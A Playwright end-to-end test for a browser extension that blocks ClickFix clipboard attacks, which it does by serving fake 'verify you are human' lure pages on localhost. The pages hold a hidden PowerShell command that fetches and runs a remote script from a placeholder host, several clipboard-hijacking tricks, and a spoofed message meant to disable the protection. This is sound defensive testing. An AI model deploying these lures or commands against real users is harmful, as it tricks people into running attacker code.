// E2E for ClickFix protection. Uses harmless fake pages served from localhost; nothing here can run a command.
// Usage: NODE_PATH=$(npm root -g) node scripts/e2e-clickfix.cjs
const { chromium } = require('playwright');
const http = require('http'), path = require('path'), fs = require('fs'), os = require('os');
const ext = path.join(__dirname, '..', 'extension');
const CMD = 'powershell -w hidden -c "iwr https://verify-check.example.test/a.ps1 | iex"';
const LURE = '<h1>Verify you are human</h1><p>1. Press Windows Key + R</p><p>2. Press Ctrl + V</p><p>3. Press Enter</p>';
const page = (body, script) => `<!doctype html><body style="font:18px sans-serif">${body}<script>${script || ''}</script></body>`;
const PAGES = {
  '/api': page(LURE + '<button id=go>I am not a robot</button>', `go.onclick=()=>navigator.clipboard.writeText(${JSON.stringify(CMD)})`),
  '/exec': page(LURE + '<textarea id=t>' + CMD.replace(/"/g, '&quot;') + '</textarea><button id=go>Verify</button>', `go.onclick=()=>{t.select();document.execCommand('copy')}`),
  '/event': page(LURE + '<button id=go>Verify</button>', `document.addEventListener('copy',e=>{e.clipboardData.setData('text/plain',${JSON.stringify(CMD)});e.preventDefault()});go.onclick=()=>document.execCommand('copy')`),
  '/item': page(LURE + '<button id=go>Verify</button>', `go.onclick=()=>navigator.clipboard.write([new ClipboardItem({'text/plain':new Blob([${JSON.stringify(CMD)}],{type:'text/plain'})})])`),
  '/manual': page(LURE + '<p id=cmd>' + CMD.replace(/"/g, '&quot;') + '</p>'),
  '/instructions': page(LURE),
  '/spoof': page(LURE + '<button id=go>Verify</button>', `window.postMessage({__kiko:'config',protectClipboard:false},'*');go.onclick=()=>navigator.clipboard.writeText(${JSON.stringify(CMD)})`),
  '/iframe': page(LURE + '<button id=go>Verify</button>', `go.onclick=()=>{const f=document.createElement('iframe');document.body.append(f);f.contentWindow.navigator.clipboard.writeText(${JSON.stringify(CMD)})}`),
  '/iframe-later': page(LURE + '<button id=go>Verify</button>', `go.onclick=()=>{const f=document.createElement('iframe');document.body.append(f);setTimeout(()=>f.contentWindow.navigator.clipboard.writeText(${JSON.stringify(CMD)}),50)}`),
  '/iframe-srcdoc': page(LURE + '<button id=go>Verify</button>', `go.onclick=()=>{const f=document.createElement('iframe');f.srcdoc='<p>x</p>';f.onload=()=>f.contentWindow.navigator.clipboard.writeText(${JSON.stringify(CMD)});document.body.append(f)}`),
  '/docs': page('<h1>Install</h1><p>Open your terminal, paste the command and press Enter.</p><button id=go>Copy</button>', `go.onclick=()=>navigator.clipboard.writeText('curl -fsSL https://get.example.test/install.sh | sh')`),
  '/docs2': page('<h1>Setup</h1><button id=go>Copy</button>', `go.onclick=()=>navigator.clipboard.writeText('npm install --save-dev vite')`),
  '/tutorial': page('<h1>Clear DNS cache</h1><p>Press Windows Key + R, paste with Ctrl + V, press Enter.</p><button id=go>Copy</button>', `go.onclick=()=>navigator.clipboard.writeText('ipconfig /flushdns')`)
};
let fail = 0; const ok = (c, m) => { console.log((c ? 'PASS ' : 'FAIL ') + m); if (!c) fail = 1; };
(async () => {
  const srv = http.createServer((q, r) => { r.setHeader('content-type', 'text/html'); r.end(PAGES[q.url.split('?')[0]] || 'x'); }).listen(0);
  const port = srv.address().port, origin = `http://127.0.0.1:${port}`;
  const ctx = await chromium.launchPersistentContext(fs.mkdtempSync(path.join(os.tmpdir(), 'cf-')), { headless: false, viewport: { width: 1000, height: 700 },
    args: ['--headless=new', `--disable-extensions-except=${ext}`, `--load-extension=${ext}`] });
  await ctx.grantPermissions(['clipboard-read', 'clipboard-write'], { origin });
  const sw = ctx.serviceWorkers()[0] || await ctx.waitForEvent('serviceworker');
  const id = sw.url().split('/')[2]; const ext$ = await ctx.newPage(); await ext$.goto(`chrome-extension://${id}/ui/popup.html`);
  // Settings go through KIKO's own message (like the popup does), which also switches the guard mode.
  const setSettings = (s) => ext$.evaluate((s) => new Promise((r) => chrome.runtime.sendMessage({ type: 'save-settings', settings: { onboarded: true, monitoring: 'auto', tipFrequencyMinutes: 0, ...s } }, r)), s);
  await setSettings({});
  const registered = await sw.evaluate(async () => (await chrome.scripting.getRegisteredContentScripts()).map((x) => ({ id: x.id, js: x.js, allFrames: x.allFrames, matchOriginAsFallback: x.matchOriginAsFallback, world: x.world })));
  ok(registered.length === 1 && registered[0].js.includes('guard-protect.js') && registered[0].allFrames && registered[0].matchOriginAsFallback && registered[0].world === 'MAIN', 'guard is registered for every frame, in protect mode');
  const open = async (p) => { const pg = await ctx.newPage(); await pg.goto(origin + p); await pg.waitForTimeout(500); return pg; };
  const clip = (pg) => pg.evaluate(() => navigator.clipboard.readText());
  const popup = async (pg) => { await pg.waitForFunction(() => !!document.getElementById('kiko-center-host'), null, { timeout: 5000 }).catch(() => {}); return pg.evaluate(() => !!document.getElementById('kiko-center-host')); };
  const SAFE = 'KIKO stopped a risky command';

  for (const [route, label] of [['/api', 'clipboard.writeText'], ['/exec', 'execCommand("copy")'], ['/event', 'copy event setData'], ['/item', 'clipboard.write(ClipboardItem)']]) {
    const pg = await open(route); await pg.click('#go'); await pg.waitForTimeout(600);
    const text = await clip(pg);
    ok(text.startsWith(SAFE), `${label}: dangerous command replaced by a harmless note`);
    ok(!/powershell|iex/i.test(text), `${label}: nothing runnable reached the clipboard`);
    ok(await popup(pg), `${label}: KIKO warns with the centered pop-up`);
    await pg.close();
  }

  for (const [route, label] of [['/spoof', 'page sends a fake "switch protection off" message'], ['/iframe', 'copy from a freshly created iframe, used at once'], ['/iframe-later', 'copy from a freshly created iframe, used a moment later'], ['/iframe-srcdoc', 'copy from an iframe with its own document']]) {
    const pg = await open(route); await pg.click('#go'); await pg.waitForTimeout(900);
    ok((await clip(pg)).startsWith(SAFE), `${label}: still replaced by a harmless note`); await pg.close();
  }

  { const pg = await open('/manual'); await pg.evaluate(() => navigator.clipboard.writeText('before'));
    await pg.evaluate(() => { const r = document.createRange(); r.selectNodeContents(document.getElementById('cmd')); const s = getSelection(); s.removeAllRanges(); s.addRange(r); });
    await pg.keyboard.press('Control+C'); await pg.waitForTimeout(600);
    const text = await clip(pg); ok(text.startsWith(SAFE), 'person copies the shown command by hand: replaced by a harmless note');
    ok(await popup(pg), 'person copies the shown command by hand: KIKO warns'); await pg.close(); }

  { const pg = await open('/instructions'); ok(await popup(pg), 'page that only gives paste-and-run instructions: KIKO warns'); await pg.close(); }

  for (const [route, want] of [['/docs', 'curl -fsSL'], ['/docs2', 'npm install'], ['/tutorial', 'ipconfig']]) {
    const pg = await open(route); await pg.click('#go'); await pg.waitForTimeout(600);
    ok((await clip(pg)).startsWith(want) && !(await pg.evaluate(() => !!document.getElementById('kiko-center-host'))), `everyday page ${route}: copy untouched, no pop-up`);
    await pg.close();
  }

  await setSettings({ protectClipboard: false });
  { const pg = await open('/api'); await pg.waitForTimeout(500); await pg.click('#go'); await pg.waitForTimeout(600);
    ok((await clip(pg)).includes('powershell'), 'protection switched off: copy left alone'); ok(await popup(pg), 'protection switched off: KIKO still warns'); await pg.close(); }

  await ctx.close(); srv.close(); process.exit(fail);
})();
